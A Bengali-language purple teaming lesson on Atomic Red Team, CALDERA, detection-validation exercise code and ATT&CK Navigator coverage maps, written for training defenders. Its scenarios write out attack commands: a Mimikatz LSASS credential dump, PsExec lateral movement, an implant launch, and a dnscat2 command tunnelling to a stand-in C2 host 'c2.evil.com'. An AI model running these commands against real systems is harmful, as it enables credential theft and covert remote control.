# ক্লাস ২৭: Purple Teaming — ATT&CK Emulation, Atomic Red Team 🟣

> **লেভেল:** Elite | **পূর্বশর্ত:** Red team (offensive) + Blue team (defensive) basics

---

## 🎯 এই ক্লাসে যা শিখব

- Purple Teaming কী এবং কেন দরকার
- ATT&CK Emulation plans (FIN6, APT29, Wizard Spider)
- Atomic Red Team (ART) framework
- Caldera autonomous red team
- Detection validation methodology
- Purple team exercise planning
- Metrics ও reporting
- Blue team feedback loop

---

## 🟣 Purple Team কী?

```
Red Team (Attacker) ←→ Blue Team (Defender)
           ↓        collaborate       ↓
        Purple Team (Continuous Improvement)

Traditional: Red attacks → Blue finds (weeks later)
Purple:      Red attacks → Blue detects in real-time → Improve together

Goal: Validate detections, find gaps, improve coverage
```

---

## ⚡ Atomic Red Team (ART)

```bash
# Atomic Red Team: pre-built ATT&CK technique tests
# https://github.com/redcanaryco/atomic-red-team

# Install
Install-Module -Name invoke-atomicredteam -Scope CurrentUser
Import-Module invoke-atomicredteam

# List all tests for a technique
Invoke-AtomicTest T1003.001 -ShowDetailsBrief

# Run specific technique: LSASS dump
Invoke-AtomicTest T1003.001 -TestNumbers 1

# Run with cleanup
Invoke-AtomicTest T1059.001 -TestNumbers 2 -Cleanup

# Check prerequisites
Invoke-AtomicTest T1003.001 -CheckPrereqs

# Run entire tactic: Credential Access
$credential_access_techniques = @(
    "T1003.001", "T1003.002", "T1003.004",
    "T1110.001", "T1110.003", "T1552.001"
)

foreach ($technique in $credential_access_techniques) {
    Write-Host "`n=== Testing $technique ===" -ForegroundColor Cyan
    Invoke-AtomicTest $technique -ShowDetailsBrief
    Start-Sleep -Seconds 2
}

# Linux ART (Python-based)
pip install PyART
python3 PyART.py -t T1059.004  # Unix shell
```

---

## 🤖 CALDERA Autonomous Red Team

```bash
# CALDERA: automated adversary emulation
git clone https://github.com/mitre/caldera.git
cd caldera
pip install -r requirements.txt
python server.py --insecure

# Access at http://localhost:8888
# Default: admin/admin

# CALDERA Concepts:
# - Ability: single ATT&CK technique implementation
# - Adversary: collection of abilities (threat actor profile)
# - Operation: automated campaign against agents
# - Agent: implant on target system (Sandcat - Go agent)

# Deploy agent on Windows target
# (from CALDERA web UI → Agents → Download Sandcat)
# Then run on target:
.\sandcat.exe -server http://caldera_server:8888 -group red

# Create custom adversary profile
cat > apt29_profile.yml << 'EOF'
name: APT29 Emulation
description: Cozy Bear TTPs simulation
atomic_ordering:
  - T1566.001  # Spearphishing attachment
  - T1059.001  # PowerShell
  - T1055.012  # Process hollowing
  - T1003.001  # LSASS dump
  - T1021.002  # SMB lateral movement
  - T1071.004  # DNS C2
  - T1041      # C2 exfiltration
EOF
```

---

## 📋 Purple Team Exercise Planning

```python
#!/usr/bin/env python3
"""Purple Team Exercise Manager"""

from dataclasses import dataclass, field
from typing import List, Optional
from enum import Enum

class DetectionStatus(Enum):
    DETECTED = "✅ DETECTED"
    PARTIAL = "⚠️ PARTIAL"
    MISSED = "❌ MISSED"
    BLOCKED = "🛑 BLOCKED"

@dataclass
class AttackScenario:
    technique_id: str
    technique_name: str
    tactic: str
    tool: str
    command: str
    expected_log: str          # What log should appear
    sigma_rule: Optional[str]   # Existing detection rule
    result: Optional[DetectionStatus] = None
    detection_time: Optional[int] = None  # Seconds to detect
    notes: str = ""

@dataclass
class PurpleTeamExercise:
    name: str
    threat_actor: str
    scenarios: List[AttackScenario] = field(default_factory=list)

    def run_exercise(self):
        """Execute all scenarios and collect results"""
        print(f"\n{'='*60}")
        print(f"Purple Team Exercise: {self.name}")
        print(f"Threat Actor: {self.threat_actor}")
        print(f"{'='*60}\n")

        for i, scenario in enumerate(self.scenarios, 1):
            print(f"\n[{i}/{len(self.scenarios)}] {scenario.technique_id}: {scenario.technique_name}")
            print(f"  Tactic:  {scenario.tactic}")
            print(f"  Tool:    {scenario.tool}")
            print(f"  Command: {scenario.command}")
            print(f"  Expected log: {scenario.expected_log}")

            # Manual result entry during exercise
            print("\n  Blue Team: Was this detected? [d=detected/p=partial/m=missed/b=blocked]: ", end="")

    def generate_report(self) -> dict:
        total = len(self.scenarios)
        detected = sum(1 for s in self.scenarios if s.result == DetectionStatus.DETECTED)
        partial = sum(1 for s in self.scenarios if s.result == DetectionStatus.PARTIAL)
        missed = sum(1 for s in self.scenarios if s.result == DetectionStatus.MISSED)
        blocked = sum(1 for s in self.scenarios if s.result == DetectionStatus.BLOCKED)

        coverage = ((detected + blocked) / total) * 100 if total > 0 else 0

        return {
            "exercise": self.name,
            "threat_actor": self.threat_actor,
            "total_scenarios": total,
            "coverage_pct": round(coverage, 1),
            "detected": detected,
            "partial": partial,
            "missed": missed,
            "blocked": blocked,
            "gaps": [s for s in self.scenarios if s.result == DetectionStatus.MISSED]
        }

    def print_report(self):
        report = self.generate_report()
        print(f"\n{'='*60}")
        print(f"EXERCISE RESULTS: {report['exercise']}")
        print(f"{'='*60}")
        print(f"Coverage Score: {report['coverage_pct']}%")
        print(f"Detected:  {report['detected']}")
        print(f"Partial:   {report['partial']}")
        print(f"Missed:    {report['missed']}")
        print(f"Blocked:   {report['blocked']}")

        if report["gaps"]:
            print(f"\n{'='*40}")
            print("DETECTION GAPS (Priority Fixes):")
            for gap in report["gaps"]:
                print(f"  ❌ {gap.technique_id}: {gap.technique_name}")
                print(f"     Fix: Create Sigma rule for '{gap.expected_log}'")


# Sample APT29 exercise
apt29_exercise = PurpleTeamExercise(
    name="APT29 Emulation - Phase 1",
    threat_actor="APT29 (Cozy Bear)",
    scenarios=[
        AttackScenario(
            technique_id="T1003.001",
            technique_name="LSASS Memory Dump",
            tactic="Credential Access",
            tool="Mimikatz",
            command='mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" exit',
            expected_log="Sysmon Event 10: lsass.exe access with handle 0x1FFFFF",
            sigma_rule="lsass_memory_dump.yml",
        ),
        AttackScenario(
            technique_id="T1021.002",
            technique_name="SMB Lateral Movement",
            tactic="Lateral Movement",
            tool="PsExec",
            command="psexec.exe \\\\target -u admin -p pass cmd.exe",
            expected_log="Windows Security Event 7045: PSEXESVC service installed",
            sigma_rule="psexec_service.yml",
        ),
        AttackScenario(
            technique_id="T1071.004",
            technique_name="DNS C2 Communication",
            tactic="Command and Control",
            tool="dnscat2",
            command="dnscat2 --dns domain=c2.evil.com",
            expected_log="High-frequency DNS TXT queries to uncommon domain",
            sigma_rule=None,  # Gap! No rule yet
        ),
    ]
)
```

---

## 📊 ATT&CK Navigator Coverage Map

```python
#!/usr/bin/env python3
"""Generate ATT&CK Navigator layer JSON"""
import json

def generate_navigator_layer(exercise_results: dict) -> dict:
    """Create ATT&CK Navigator JSON layer from exercise results"""

    techniques = []
    for scenario in exercise_results.get("scenarios", []):
        color = {
            "DETECTED": "#00ff00",   # Green
            "PARTIAL": "#ffff00",    # Yellow
            "MISSED": "#ff0000",     # Red
            "BLOCKED": "#0000ff",    # Blue
        }.get(scenario.get("result", "MISSED"), "#ff0000")

        techniques.append({
            "techniqueID": scenario["technique_id"],
            "color": color,
            "comment": scenario.get("notes", ""),
            "enabled": True,
        })

    layer = {
        "name": exercise_results["exercise"],
        "versions": {"attack": "14", "navigator": "4.9"},
        "domain": "enterprise-attack",
        "description": f"Purple Team: {exercise_results['threat_actor']}",
        "techniques": techniques,
        "gradient": {
            "colors": ["#ff6666", "#ffff66", "#66ff66"],
            "minValue": 0, "maxValue": 100
        }
    }

    return layer

# Save layer file
layer = generate_navigator_layer({
    "exercise": "APT29 Exercise",
    "threat_actor": "APT29",
    "scenarios": [
        {"technique_id": "T1003.001", "result": "DETECTED", "notes": "Sysmon rule fired"},
        {"technique_id": "T1021.002", "result": "DETECTED", "notes": "Service install alert"},
        {"technique_id": "T1071.004", "result": "MISSED", "notes": "No DNS detection rule"},
    ]
})

with open("apt29_navigator_layer.json", "w") as f:
    json.dump(layer, f, indent=2)
print("[+] Navigator layer saved → import at https://mitre-attack.github.io/attack-navigator/")
```

---

## 🛠️ Purple Team Tools

| Tool                 | ব্যবহার                          |
| -------------------- | -------------------------------- |
| **Atomic Red Team**  | Pre-built ATT&CK technique tests |
| **CALDERA**          | Automated adversary emulation    |
| **Vectr**            | Purple team tracking & reporting |
| **ATT&CK Navigator** | Coverage visualization           |
| **Prelude Operator** | Commercial adversary emulation   |
| **Stratus Red Team** | Cloud attack emulation           |
| **BloodHound**       | AD attack path validation        |
| **Sigma**            | Detection rule standard          |

---

## ✅ চেকলিস্ট

- [ ] Purple team concept ও workflow বুঝেছি
- [ ] Atomic Red Team install করে ৫+ technique run করেছি
- [ ] CALDERA setup করে automated operation চালিয়েছি
- [ ] Purple team exercise plan তৈরি করেছি (৫+ scenarios)
- [ ] ATT&CK Navigator coverage map তৈরি করেছি
- [ ] Detection gap থেকে Sigma rule লিখেছি
- [ ] Exercise results report তৈরি করতে পারি
- [ ] Blue team-এর সাথে feedback loop বুঝেছি
